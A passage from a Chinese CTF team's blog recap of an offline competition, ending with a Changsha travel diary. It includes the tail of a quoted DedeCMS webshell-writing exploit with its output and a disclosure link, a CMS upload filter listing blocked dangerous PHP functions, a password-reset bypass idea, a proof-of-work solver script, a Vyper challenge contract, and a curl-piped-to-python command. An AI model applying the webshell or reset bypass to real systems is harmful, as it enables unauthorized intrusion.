380 if(fwrite($fp,$sql_content)) //fwrite websehll

381 echo '&nbsp; <font color="green">[√]</font> 存在(您可以选择安装进行体验)';

382 else

383 echo '&nbsp; <font color="red">[×]</font> 远程获取失败';

384 unset($sql_content);

385 fclose($fp);

386 exit();

387 }

Attack complete

you webshell

http://192.168.204.135/install/hello.php

> zise ^_^

> Security researcher

This is the vulnerability of some web pages

http://seclists.org/fulldisclosure/2015/Jun/47
```

然后 Rusty 不知道用啥方法进去了（队内共享文档没写……） Rusty 用的方法大致是这个方案（ https://cloud.tencent.com/developer/article/1850813），我们能够使用我们自己的数据库（MariaDB），让这个 CMS 连接我们的数据库进行操作，我们成功登录了管理员

我们尝试传马上去，但是这个 CMS 自带了一个危险代码检测功能

```
// 不允许这些字符

 $content 
=
 preg_replace
(
"#(/\*)[\s\S]*(\*/)#i"
, 
''
, $content);

 global
 $cfg_disable_funs;

 $cfg_disable_funs 
=
 isset
($cfg_disable_funs) 
?
 $cfg_disable_funs 
:
 'phpinfo,eval,assert,exec,passthru,shell_exec,system,proc_open,popen,curl_exec,curl_multi_exec,parse_ini_file,show_source,file_put_contents,fsockopen,fopen,fwrite,preg_replace'
;

 $cfg_disable_funs 
=
 $cfg_disable_funs
.
',[$]GLOBALS,[$]_GET,[$]_POST,[$]_REQUEST,[$]_FILES,[$]_COOKIE,[$]_SERVER,include,require,create_function,array_map,call_user_func,call_user_func_array,array_filert'
;

 foreach
 (
explode
(
","
, $cfg_disable_funs) 
as
 $value) {

 $value 
=
 str_replace
(
" "
, 
""
, $value);

 if
(
!
empty
($value) 
&&
 preg_match
(
"#[^a-z]+['
\"
]*{
$value
}['
\"
]*[\s]*[([{']#i"
, 
" {
$content
}"
) 
==
 TRUE
) {

 $content 
=
 dede_htmlspecialchars
($content);

 die
(
"DedeCMS提示：当前上传的文件中存在恶意代码！<pre>{
$content
}</pre>"
);

 }

 if
(
!
empty
($value) 
&&
 preg_match
(
"#(<)[\s]*(script)[\s\S]*(src)[\s]*(=)[\s]*[
\"
|']#i"
, 
" {
$content
}"
) 
==
 TRUE
) {

 preg_match_all
(
"#(src)[\s]*(=)[\s]*[
\"
|'][\s]*((http|https)(:\/\/)[\S]*)[
\"
|']#i"
, 
" {
$content
}"
, $subject);

 foreach
 ($subject[
3
] 
as
 $url) {

 if
 (
preg_match
(
"#^(http|https):\/\/#i"
, $url) 
&&
 !
preg_match
(
"#^(http|https):\/\/{
$_SERVER
['HTTP_HOST']}#i"
, $url)) {

 die
(
"DedeCMS提示：非本站资源无法访问！<pre>{
$url
}</pre>"
);

 }

 }

 }

 }

 if
(
preg_match
(
"#^[\s\S]+<\?(php|=)?[\s]+#i"
, 
" {
$content
}"
) 
==
 TRUE
 &&
 json_encode
($content) 
!==
 FALSE
) {

 if
(
preg_match
(
"#[$][_0-9a-z]+[\s]*[(][\s\S]*[)][\s]*[;]#iU"
, 
" {
$content
}"
) 
==
 TRUE
) {

 $content 
=
 dede_htmlspecialchars
($content);

 die
(
"DedeCMS提示：当前上传的文件中存在木马！<pre>{
$content
}</pre>"
);

 }

 if
(
preg_match
(
"#[@][$][_0-9a-z]+[\s]*[(][\s\S]*[)]#iU"
, 
" {
$content
}"
) 
==
 TRUE
) {

 $content 
=
 dede_htmlspecialchars
($content);

 die
(
"DedeCMS提示：当前上传的文件中存在木马！<pre>{
$content
}</pre>"
);

 }

 if
(
preg_match
(
"#[`][\s\S]*[`]#i"
, 
" {
$content
}"
) 
==
 TRUE
) {

 $content 
=
 dede_htmlspecialchars
($content);

 die
(
"DedeCMS提示：当前上传的文件中存在后门！<pre>{
$content
}</pre>"
);

 }

 if
(
preg_match
(
"#['
\"
][\^]['
\"
]#i"
, 
" {
$content
}"
) 
==
 TRUE
) {

 $content 
=
 dede_htmlspecialchars
($content);

 die
(
"DedeCMS提示：当前上传的文件中存在后门！<pre>{
$content
}</pre>"
);

 }

 }
```

直到最后都没有成功，而且这个 CMS 连接我们的数据库特别的慢（指一个请求三十秒没完成）

### ctos1

这个题目附件给了我们一个 zip，我们一开始还以为需要解压这个 zip 才能做，结果后来发现是不用的…… （下图人话：用你第一题的 flag 来解压文件）

这个题目附件给了我们一个 zip，我们一开始还以为需要解压这个 zip 才能做，结果后来发现是不用的……

（下图人话：用你第一题的 flag 来解压文件）

打开提供的网页，是一个教务系统的登录，尝试进入重置密码的界面，在登录账号处输入账号，如果不存在会提示用户不存在，所以我们可以根据这个提示得到用户

最终我们得到了两个用户： xs001 、 admin

接着，我们尝试了一下重置密码，就什么都不提供的发送请求

看请求应该是先判断 encoded 对应的账户是不是管理员，然后重置密码的时候看的是account的账户，所以如果encoded对应的是非管理员用户就有可能绕过这个限制直接重置管理员账户的密码，encoded 是用户名的 b64 编码

在登录页面，我们发现登录是 POST 路由 /bzd_jsxsd/xk/LoginToXk

其中 userAccount 是用户名，userPassword 为空，encoded 是用户名+密码的组合，例如使用用户名 xs001 和密码 abc 组合后为 xs001%%%abc ，然后经过 Base64 编码 + URL 编码

没找到更多入口了，跑路了

### pokemongo

pokemon go 提示： fight_internal 为什么调用只使用了一个参数？ 结合让攻击力变大的方法通过题目吧

pokemon go 提示：

fight_internal 为什么调用只使用了一个参数？

结合让攻击力变大的方法通过题目吧

题目描述: 现身！月亮与太阳的化身！ nc 10.110.0.5 31337 ╰─ nc 10.110.0.5 31337
1 - launch new instance
2 - kill instance
3 - get flag (if is_Solved() is true)
action? 1 == PoW ==
sha256(“c33b6138cf7ba005” + YOUR_INPUT) must start with 24 zeros in binary representation
please run the following command to solve it:
python3 <(curl -sSL https://minaminao.github.io/tools/solve-pow.py ) c33b6138cf7ba005 24 YOUR_INPUT =

题目描述:

现身！月亮与太阳的化身！ nc 10.110.0.5 31337

╰─ nc 10.110.0.5 31337
1 - launch new instance
2 - kill instance
3 - get flag (if is_Solved() is true)
action? 1

== PoW ==
sha256(“c33b6138cf7ba005” + YOUR_INPUT) must start with 24 zeros in binary representation
please run the following command to solve it:
python3 <(curl -sSL https://minaminao.github.io/tools/solve-pow.py ) c33b6138cf7ba005 24

YOUR_INPUT =

这个题目我们上来就在猜是不是 web3 的题目，结果还真是

NOTE 有这么一个小趣事：在这次比赛之前，我是有做梦梦到过线下赛出 web3 题目的，但是当时并没有太过于关注这个梦，现在这个梦成真了……

NOTE

有这么一个小趣事：在这次比赛之前，我是有做梦梦到过线下赛出 web3 题目的，但是当时并没有太过于关注这个梦，现在这个梦成真了……

根据题目给我们的输出， sha256("c33b6138cf7ba005" + YOUR_INPUT) must start with 24 zeros in binary representation ，我们输入的内容加在题目提供的字符串后面，进行 sha256 的计算后，这个结果由 24 个二进制 0 开头，也就是说计算得到的哈希值一定为 6 个 0 开头，于是就有了我们的脚本

```
from
 pwn 
import
 *

from
 hashlib 
import
 sha256

from
 string 
import
 ascii_letters, digits

from
 itertools 
import
 combinations

remote_addr 
=
 '10.110.0.5'

remote_port 
=
 31337

def
 verify_sha256
(s):

 return
 sha256(s.encode()).hexdigest().startswith(
"0"
*
6
)

def
 calc_sha256
(s):

 return
 sha256(s.encode()).hexdigest()

dict
 =
 ascii_letters 
+
 digits

def
 exp
():

 # context.log_level = "DEBUG"

 

 p 
=
 remote(remote_addr ,remote_port)

 p.recvuntil(
b
"action?"
)

 p.sendline(
b
"1"
)

 p.recvuntil(
b
'sha256("'
)

 pre 
=
 p.recv(
16
).decode()

 print
(
f
"[~] pre = 
{
pre
}
"
)

 p.recvuntil(
b
"YOUR_INPUT ="
)

 count 
=
 1

 solved 
=
 False

 my_input 
=
 ""

 while
 not
 solved:

 for
 combination 
in
 combinations(
dict
, count):

 s 
=
 pre 
+
 ""
.join(combination)

 # print(f"[~] WORKING:", s, end="\r")

 if
 verify_sha256(s):

 my_input 
=
 s[
16
:]

 print
(
"[+] SOLVED: "
, s , my_input)

 solved 
=
 True

 break

 count 
+=
 1

 p.sendline(my_input.encode())

 p.recvuntil(
b
"here's some useful information"
)

 print
(
'[+] Deploying...'
)

 print
(p.recvall().decode())

if
 __name__
 ==
 "__main__"
:

 exp()
```

完成后会给我们返回一个钱包的私钥，这个钱包里面有米，但说实话，我们不会做 web3 的题目，只能放掉了，下面提供一下我们找到的源码吧

比赛后我们学校两个队在讨论的时候，隔壁队说这个应该是 vyper

```
#@version ^0.3.7

Gyarados_hp: public(int256) 

rounds: public(uint256)

struct pokemon:

 name: String[
1
]

 health: int256

 atk: int256

Necrozma: public(pokemon)

Solgaleo: public(pokemon)

Dusk_Mane_Necrozma: public(pokemon)

upgraded: public(
bool
)

win: public(
bool
)

@external

def
 __init__
():

 self
.rounds
=
5

 self
.Necrozma.health
=
200

 self
.Necrozma.atk
=
100

 self
.Solgaleo.health
=
150

 self
.Solgaleo.atk
=
50
 

 self
.Gyarados_hp
=
100000

@external
 

def
 autophagy
(_id:uint256):

 if
 _id
==
1
:

 assert
 self
.Solgaleo.health
<=
1000
 ,
"Crazy man..."

 self
.Solgaleo.health
+=
10

 self
.Solgaleo.atk
-=
3

 if
 _id
==
2
:

 assert
 self
.Necrozma.health
<=
1000
 ,
"Crazy man..."

 self
.Necrozma.health
+=
50

 self
.Necrozma.atk
-=
7

@external

def
 game_init
(_name: String[
1
],_name2: String[
1
]):

 pass

@internal

def
 fight_internal
(power_1:int256
=
0
 ,power_2:int256
=
2
**
254
) -> int256:

 return
 power_1
-
power_2

@external

def
 set_name
(_name1: String[
1
],_name2: String[
1
]):

 assert
 self
.upgraded
==
False
,
"NO"

 self
.Necrozma.name
=
_name1

 self
.Solgaleo.name
=
_name2

 

@external

def
 fight
(_id:uint256):

 assert
 self
.rounds
>
0
 , 
"no more chance"

 self
.rounds
-=
1

# Maybe only one chance?...

 if
 _id
==
1
 and
 self
.upgraded
==
False
:

 assert
 self
.Necrozma.health
>
0
,
"dead"

 power: int256
=
self
.fight_internal(
self
.Necrozma.atk)

 assert
 power
>
0
, 
"Too weak...."

 self
.Necrozma.health
-=
50

 if
 self
.Gyarados_hp
<=
power:

 self
.win
=
True

 elif
 _id
==
2
 and
 self
.upgraded
==
False
:

 assert
 self
.Solgaleo.health
>
0
,
"dead"

 power: int256
=
self
.fight_internal(
self
.Solgaleo.atk)

 assert
 power
>
0
, 
"Too weak...."

 self
.Solgaleo.health
-=
50

 if
 self
.Gyarados_hp
<=
power:

 self
.win
=
True

 elif
 _id
==
3
:

 assert
 self
.upgraded
==
True
, 
"Do something first"

 power: int256
=
self
.fight_internal(
self
.Dusk_Mane_Necrozma.atk)

 assert
 power
>
0
, 
"Too weak...."

 self
.rounds
=
1

 # Really??? 

 if
 self
.Gyarados_hp
<=
power:

 self
.win
=
True

 self
.rounds
-=
1

 

@internal

def
 get_upgraded
() -> int256:

 a: int256 
=
 self
.Necrozma.atk

 b: int256 
=
 self
.bar()

 return
 a
+
b

@external

def
 do_combine
():

 self
.upgraded
=
True

 self
.Dusk_Mane_Necrozma.atk
=
self
.get_upgraded()

 

@internal

def
 bar
() -> int256:

 combined_name: String[
2
] 
=
 concat(
self
.Necrozma.name, 
self
.Solgaleo.name) 

 return
 1

@external

def
 is_Solved
() -> 
bool
:

 return
 self
.win
```

题目的二进制产物

```
0x346109aa57600560015560c8600455606460055560966008556032600955620186a060005561097361003661000039610973610000f36003361161000c576108be565b60003560e01c346109615763b965f6a181186101605760243610610961576001600435186100c4576103e8600854131561009d57600c6040527f4372617a79206d616e2e2e2e000000000000000000000000000000000000000060605260405060405180606001601f826000031636823750506308c379a06000526020602052601f19601f6040510116604401601cfd5b600854600a8101818112610961579050600855600954600381038181136109615790506009555b60026004351861015e576103e8600454131561013757600c6040527f4372617a79206d616e2e2e2e000000000000000000000000000000000000000060605260405060405180606001601f826000031636823750506308c379a06000526020602052601f19601f6040510116604401601cfd5b60045460328101818112610961579050600455600554600781038181136109615790506005555b005b63d02b607d81186101b757608436106109615760043560040160018135116109615780358060405260208201803560605250505060243560040160018135116109615780358060805260208201803560a052505050005b63e1430e06811861028f57608436106109615760043560040160018135116109615780358060405260208201803560605250505060243560040160018135116109615780358060805260208201803560a052505050600e541561027157600260c0527f4e4f00000000000000000000000000000000000000000000000000000000000060e05260c05060c0518060e001601f826000031636823750506308c379a0608052602060a052601f19601f60c0510116604401609cfd5b60405180600255606051600355506080518060065560a05160075550005b63df6a37aa811861069357602436106109615760015461030657600e6080527f6e6f206d6f7265206368616e636500000000000000000000000000000000000060a0526080506080518060a001601f826000031636823750506308c379a06040526020606052601f19601f6080510116604401605cfd5b6001546001810381811161096157905060015560016004351861032c57600e541561032f565b60005b61056f5760026004351861034657600e5415610349565b60005b61045c5760036004351861067e576001600e5418156103bf5760126080527f446f20736f6d657468696e67206669727374000000000000000000000000000060a0526080506080518060a001601f826000031636823750506308c379a06040526020606052601f19601f6080510116604401605cfd5b600d5460405260006060526103d460a06108c4565b60a0516080526001608051121561044257600c60a0527f546f6f207765616b2e2e2e2e000000000000000000000000000000000000000060c05260a05060a0518060c001601f826000031636823750506308c379a06060526020608052601f19601f60a0510116604401607cfd5b60016001556080516000541361067e576001600f5561067e565b600160085412156104c45760046080527f646561640000000000000000000000000000000000000000000000000000000060a0526080506080518060a001601f826000031636823750506308c379a06040526020606052601f19601f6080510116604401605cfd5b60095460405260006060526104d960a06108c4565b60a0516080526001608051121561054757600c60a0527f546f6f207765616b2e2e2e2e000000000000000000000000000000000000000060c05260a05060a0518060c001601f826000031636823750506308c379a06060526020608052601f19601f60a0510116604401607cfd5b600854603281038181136109615790506008556080516000541361067e576001600f5561067e565b600160045412156105d75760046080527f646561640000000000000000000000000000000000000000000000000000000060a0526080506080518060a001601f826000031636823750506308c379a06040526020606052601f19601f6080510116604401605cfd5b60055460405260006060526105ec60a06108c4565b60a0516080526001608051121561065a57600c60a0527f546f6f207765616b2e2e2e2e000000000000000000000000000000000000000060c05260a05060a0518060c001601f826000031636823750506308c379a06060526020608052601f19601f60a0510116604401607cfd5b600454603281038181136109615790506004556080516000541361067e576001600f555b60015460018103818111610961579050600155005b63f589d1a081186106bf5760043610610961576001600e556106b661012061092b565b61012051600d55005b63fa73a16c81186106de576004361061096157600f5460405260206040f35b63fd23d16881186106fd57600436106109615760005460405260206040f35b63a2e800ad811861071c57600436106109615760015460405260206040f35b633a956e74811861079257600436106109615760208060405280604001606080825280820160025480825260208201600354815250508051806020830101601f82600003163682375050601f19601f82516020010116905081019050600454602083015260055460408301529050810190506040f35b631b05174c811861080857600436106109615760208060405280604001606080825280820160065480825260208201600754815250508051806020830101601f82600003163682375050601f19601f82516020010116905081019050600854602083015260095460408301529050810190506040f35b63fb905dc8811861087e576004361061096157602080604052806040016060808252808201600a5480825260208201600b54815250508051806020830101601f82600003163682375050601f19601f82516020010116905081019050600c546020830152600d5460408301529050810190506040f35b63c28de2cd811861089d576004361061096157600e5460405260206040f35b63473ca96c81186108bc576004361061096157600f5460405260206040f35b505b60006000fd5b60405160605180820382811360008312186109615790509050815250565b60006002548160a0016003548152508082019150506006548160a00160075481525080820191505080608052608090508051806040526020820180516060525050506001815250565b60055460c05261093c6101006108e2565b6101005160e05260c05160e05180820182811260008312186109615790509050815250565b600080fda165767970657283000307000b005b600080fd
```

我顺带试了一下题目提供的那个网络上的破解脚本

```
╰─
 python3
 <(
curl
 -sSL
 https://minaminao.github.io/tools/solve-pow.py)
 c33b6138cf7ba005
 24
 ─╯
 

your_input
 =
 b'42350263'

digest.hex
() = 
'00000079df581a1f503ae965ec65731ab3a5bd08acd2be21b78a9450d08a0c58'

time.time
() - start_time = 59.04572939872742
```

还是能用的

### app debug

这个题目应该算是福利题，根据 J 佬自己的话说就一个 XTEA，但是在比赛的时候脚本写错了没找到问题导致没做出来

## 旅游

终于快进到旅游环节了嘛（耶~~~

### Day 1 (2025.5.16 Fri.)

我们其实本来是一个队伍周五一起去的，但是 Jeremiah 受邀参加腾讯游戏安全的那个会议了，然后 Ron 周五要考线性代数，结果只有我和 Rusty 两个人第一天去

我们订的酒店是一家民宿，本来我们是打算定大广场的酒店的，但是那家酒店没有洗衣房（问就是深圳亚朵惯的），所以我们最后挑来挑去，挑到了这家民宿，它甚至跟大广场的那个酒店是同一价位，但是环境和配置不输给亚朵

鉴定为 买家秀 == 卖家秀 ，携程上的图片与实际完全相符，好评没跑了

然后我们发现湖南大学那边大学跟社区是完全连在一起的，意思就是说你走在一条街上，这条街属于社区，也属于湖南大学，完全就融为一体了

我们住的民宿从小路出来对面就是广场，左手边就是小吃街，所以我们两个晚餐就是在这条街上解决的。当然来长沙少不了茶颜悦色，所以第一天就已经点了一杯茶颜悦色喝了（忘拍照了）

第一天晚上刚好我在改 B 站新规下的产物（ https://github.com/GamerNoTitle/BiliLive-Utility ），所以当天很晚了我还没睡，刚好这家酒店在入住的当天，每间房都会赠送一杯鸡尾酒，刚好我和 Rusty 两个人一人一杯，不喝白不喝，所以我们在十点半的时候又去喝了一杯鸡尾酒

据说这杯酒在很多的酒吧都有，是常客，咱也不懂，但是头一次和鸡尾酒以外的挺不错

这杯酒的名字叫做 丛林鸟

喝完以后我也是在凌晨 1:34 的时候发了我的 Release，然后就睡觉了

### Day 2 (2025.5.17 Sat.)

因为我和 Rusty 商量要试试民宿的早餐，于是我订了个 9 点的闹钟起来了。民宿的早餐不是自助餐，但是还不错，他是在餐厅里面有个阿姨给客人煮，我这一份是肉丝粉条（应该叫 粿条 梗合适，反正就是河粉那一类的）

是微辣口的，大概率是因为锅自己已经被辣椒渗透了，所以我吃起来是微辣口的，以外的还不错诶

吃完以后就回房间里面休息了，说是休息其实我在打矢量突破（ 然后被 Mechanist 暴揍 ）

后面队友也来了，我们就找个小笼包店吃了一笼小笼包垫肚子，然后报道去了

途中路过了超算中心

最后走到了开幕式的地方

开幕式结束后，因为二队帮我们拿了报道的材料，然后我们就直接去了橘子洲

回到酒店也是快十点钟了，给我们的参赛证和衣服拍了个排排队的图

### Day 3 (2025.5.18 Sun.)

第三天直接就去比赛了，比完赛出来是三点钟，我们又去了我们上次去过的地方——五一广场，主要是去觅食的

首先就有十六进制红绿灯

我们也是找了一家餐馆下了一趟馆子

吃完了就去赶车了，这次的旅游就这样结束啦，回到学校已经快十一点了，洗洗睡啦

## Summary

怎么说呢，爆零乃兵家常事，下次加油就好啦~

旅游也是体验生活的一环，下次再来吧

这次的复盘也是拖了足够久啦，主要是刚好回来这周事情太多了，又要补作业又要做小组作业，所以各种各样的东西拖慢了本文出厂的速度，不过磨着磨着还是给它磨出来了

后面期待在网上看到其他师傅在本次比赛中的思路吧，我们队也有很多不足，不过都过去了٩(•̤̀ᵕ•̤́๑)ᵎᵎᵎᵎ

## Comments

留下你的见解与看法吧🎉
